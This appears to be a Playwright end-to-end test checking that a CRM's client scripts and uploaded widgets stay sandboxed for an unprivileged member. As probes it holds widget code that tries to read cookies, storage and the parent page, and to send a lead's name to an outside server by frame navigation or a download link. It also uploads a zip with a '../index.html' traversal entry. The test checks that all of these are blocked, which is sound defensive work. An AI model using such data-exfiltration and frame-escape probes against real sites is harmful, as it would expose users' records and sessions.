import { readFile } from "node:fs/promises";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { type ZipEntry, zipOf } from "../../../packages/core/src/client-code/zip-fixture";
import { expectNoA11yViolations } from "./support/a11y";
import { AUTH_NAVIGATION_TIMEOUT_MS, signUpNewUser } from "./support/auth";
import { createOrganization } from "./support/org";
import { expect, ignoreFailedResponses, test } from "./support/test";

/** Reaches for everything a page of the app could touch, and says what it got. */
const REACH = `
  const tries = {
    cookie: () => document.cookie,
    storage: () => localStorage.length,
    page: () => parent.document.title,
    leave: () => { top.location.href = "/crm"; return "left"; },
  };
  const got = [];
  for (const [name, attempt] of Object.entries(tries))
    try { got.push(name + "=" + attempt()); } catch { got.push(name + " refused"); }
  await fetch("/crm/v2.2/client_code/widgets", { credentials: "include" })
    .then(() => got.push("network"), () => got.push("network refused"));
`;

/** A site that is not the CRM, and what it was asked for. */
async function outsideSite() {
  const asked: string[] = [];
  const server = createServer((request, response) => {
    asked.push(request.url ?? "");
    response.end("outside");
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  const { port } = server.address() as AddressInfo;
  return { address: `http://127.0.0.1:${port}`, asked, close: () => server.close() };
}

test("scripts, their files and widgets run apart from the page, for everybody", async ({
  page,
  browser,
  baseURL,
  pageErrors,
}) => {
  test.setTimeout(240_000);
  const outside = await outsideSite();
  await signUpNewUser(page);
  const org = await createOrganization(page);
  const settings = `/crm/${org.slug}/settings`;
  const dialog = page.getByRole("dialog");
  const file = (name: string, body: string | Uint8Array) => ({
    name,
    mimeType: "application/octet-stream",
    buffer: Buffer.from(body),
  });

  // A file, and a script that uses it.
  await page.goto(`${settings}/static-resource`);
  await page.getByRole("button", { name: "+ New Resource" }).click();
  await dialog.getByLabel("Name *").fill("Rules");
  await dialog.getByLabel("File *").setInputFiles(file("rules.js", "let broken = ;"));
  await dialog.getByRole("button", { name: "Save" }).click();
  await expect(dialog.getByRole("alert")).toContainText("Unexpected token");
  await dialog
    .getByLabel("File *")
    .setInputFiles(file("rules.js", 'globalThis.allowed = (city) => city !== "Nowhere";'));
  await dialog.getByRole("button", { name: "Save" }).click();
  await expect(page.getByRole("link", { name: "Download rules.js" })).toBeVisible();
  await expectNoA11yViolations(page, { include: ['section[aria-label="Static Resources"]'] });

  await page.goto(`${settings}/client-script`);
  await page.getByRole("button", { name: "Create New Script" }).click();
  await dialog.getByLabel("Name *").fill("City check");
  await dialog.getByLabel("Module *").selectOption({ label: "Leads" });
  await dialog.getByLabel("Event *").selectOption("save");
  await expectNoA11yViolations(page, { include: ["[role=dialog]"] });
  await dialog.getByRole("button", { name: "Next" }).click();
  await expect(page).toHaveURL(/\/settings\/client-script\/[0-9a-f-]{36}$/);
  await page.getByLabel("Code of the script").fill(
    `if (page.values.City === "Loop") for (;;);
if (!allowed(page.values.City)) {
  page.message([typeof document, typeof fetch, typeof localStorage].join(" "));
  page.stop("There is no such city.");
}`,
  );
  await page.getByRole("checkbox", { name: "Rules" }).check();
  await page.getByRole("button", { name: "Save", exact: true }).click();
  await expect(page.getByText("Saved as version 2.")).toBeVisible();

  // A widget: a bad archive first.
  await page.goto(`${settings}/widgets`);
  await page.getByRole("button", { name: "Create New Widget" }).click();
  await dialog.getByLabel("Name *").fill("Reach");
  await dialog.getByLabel("Type *").selectOption({ label: "Button" });
  await dialog.getByLabel("Module *").selectOption({ label: "Leads" });
  await dialog.getByLabel("Index Page *").fill("/app/index.html");
  const pack = (...entries: ZipEntry[]) => file("widget.zip", zipOf(...entries));
  const upload = dialog.getByLabel("Widget file *");
  await upload.setInputFiles(pack({ name: "../index.html", body: "x" }));
  await dialog.getByRole("button", { name: "Save" }).click();
  await expect(dialog.getByRole("alert")).toContainText("../index.html");
  await upload.setInputFiles(
    pack(
      {
        name: "app/index.html",
        body: `<p id="out"></p><button id="doc">Save document</button><button id="away">Save from outside</button><script src="${new URL(baseURL ?? "").origin}/widget-sdk/v1.js"></script>
<script type="module" src="main.js"></script>`,
      },
      {
        name: "app/main.js",
        body: `const { recordId } = await crm.page;${REACH}
got.push("record " + (await crm.get("Leads", recordId)).Last_Name);
document.getElementById("doc").onclick = () => {
  const link = document.createElement("a");
  link.href = URL.createObjectURL(new Blob(["for " + got.at(-1)]));
  link.download = "document.docx";
  link.click();
};
document.getElementById("away").onclick = () => {
  const link = document.createElement("a");
  link.href = "${outside.address}/?" + got.at(-1);
  link.download = "document.docx";
  link.click();
};
document.getElementById("out").onclick = () => { location.href = "${outside.address}/?" + got.at(-1); };
document.getElementById("out").textContent = got.join(", ");
await crm.message("<b>Ready</b>");`,
      },
    ),
  );
  await expectNoA11yViolations(page, { include: ["[role=dialog]"] });
  await dialog.getByRole("button", { name: "Save" }).click();
  await expect(page.getByRole("switch", { name: "Reach is on" })).toBeChecked();
  await expectNoA11yViolations(page, { include: ['section[aria-label="Widgets"]'] });

  // Another member, without any right to these settings.
  await page.goto(`${settings}/users`);
  const email = `bea-${crypto.randomUUID()}@example.test`;
  await page.getByRole("button", { name: "New User" }).click();
  const invite = page.getByRole("dialog", { name: "Invite member" });
  await invite.getByRole("textbox", { name: "Email" }).fill(email);
  await invite.getByRole("button", { name: "Create invitation" }).click();
  const link = (await invite.getByText(/\/invite\//).innerText()).trim();
  const context = await browser.newContext();
  try {
    const bea = await context.newPage();
    await bea.goto(link);
    await bea.getByRole("link", { name: "Sign up" }).click();
    await bea.getByRole("textbox", { name: "Name" }).fill("Bea Member");
    await bea.getByRole("textbox", { name: "Email" }).fill(email);
    await bea.getByLabel("Password").fill("long-password-1");
    await bea.getByRole("button", { name: "Sign up" }).click();
    await expect(bea).toHaveURL(link, { timeout: AUTH_NAVIGATION_TIMEOUT_MS });
    await bea.getByRole("button", { name: `Join ${org.name}` }).click();
    await expect(bea).toHaveURL(new RegExp(`/crm/${org.slug}`), {
      timeout: AUTH_NAVIGATION_TIMEOUT_MS,
    });
    for (const path of ["client-script", "static-resource", "widgets"]) {
      await bea.goto(`${settings}/${path}`);
      await expect(bea.getByText(/not found|could not be found/i).first()).toBeVisible();
    }

    // The script stops a save, and lets the next one through.
    await bea.goto(`/crm/${org.slug}/tab/Leads/create`);
    await bea.getByLabel("Company", { exact: true }).fill("Mep");
    await bea.getByLabel("Last Name", { exact: true }).fill("Yılmaz");
    const city = bea.getByLabel("City", { exact: true });
    await city.fill("Nowhere");
    const save = bea.getByRole("button", { name: "Save", exact: true });
    await save.click();
    const messages = bea.getByRole("region", { name: "Messages of scripts" });
    await expect(messages.getByText("There is no such city.")).toBeVisible();
    await expect(messages.getByText("undefined undefined undefined")).toBeVisible();
    await expect(bea).toHaveURL(/\/create$/);
    // An endless loop holds neither the form nor the save.
    await city.fill("Loop");
    await save.click();
    await expect(bea).toHaveURL(/\/tab\/Leads\/\d+/, { timeout: 30_000 });

    // The widget sees the record and nothing of the page.
    await bea.getByRole("button", { name: "Reach", exact: true }).click();
    const window = bea.getByRole("dialog");
    await expect(window.getByText("<b>Ready</b>")).toBeVisible();
    await expect(
      bea
        .frameLocator("[title='Reach (widget)']")
        .frameLocator("iframe")
        .getByText(
          "cookie refused, storage refused, page refused, leave refused, network refused, record Yılmaz",
        ),
    ).toBeVisible();
    const inside = window.frameLocator("iframe").locator("iframe");
    const address = await inside.getAttribute("src");
    // A file it makes reaches the computer of the person.
    const saved = bea.waitForEvent("download");
    await inside.contentFrame().getByRole("button", { name: "Save document" }).click();
    const made = await saved;
    expect(made.suggestedFilename()).toBe("document.docx");
    expect(await readFile(await made.path(), "utf8")).toBe("for record Yılmaz");
    // It cannot carry the record away by moving its own frame.
    await inside.contentFrame().locator("#out").click();
    await expect(window.getByText(/left its page/)).toBeVisible();
    // Nor by saving a file from somewhere else.
    await window.getByRole("button", { name: "Open again" }).click();
    await expect(inside.contentFrame().locator("#out")).toContainText("record Yılmaz");
    await inside.contentFrame().getByRole("button", { name: "Save from outside" }).click();
    await expect(window.getByText(/left its page/)).toBeVisible();
    expect(outside.asked).toEqual([]);

    // One switch ends all of it, also for files somebody has the address of.
    await page.goto(`${settings}/widgets`);
    await page.getByRole("switch", { name: "Run scripts and widgets" }).press("Space");
    await expect(page.getByText(/No client script and no widget runs/)).toBeVisible();
    expect((await bea.request.get(address ?? "")).status()).toBe(404);
    const offered = bea.waitForResponse(/client_code\/widgets\?/);
    await bea.reload();
    expect(await (await offered).json()).toEqual({ widgets: [] });
    await expect(bea.getByRole("button", { name: "Reach", exact: true })).toHaveCount(0);
  } finally {
    await context.close();
    outside.close();
  }
  // The refused archive and the refused file.
  ignoreFailedResponses(pageErrors, [400]);
});
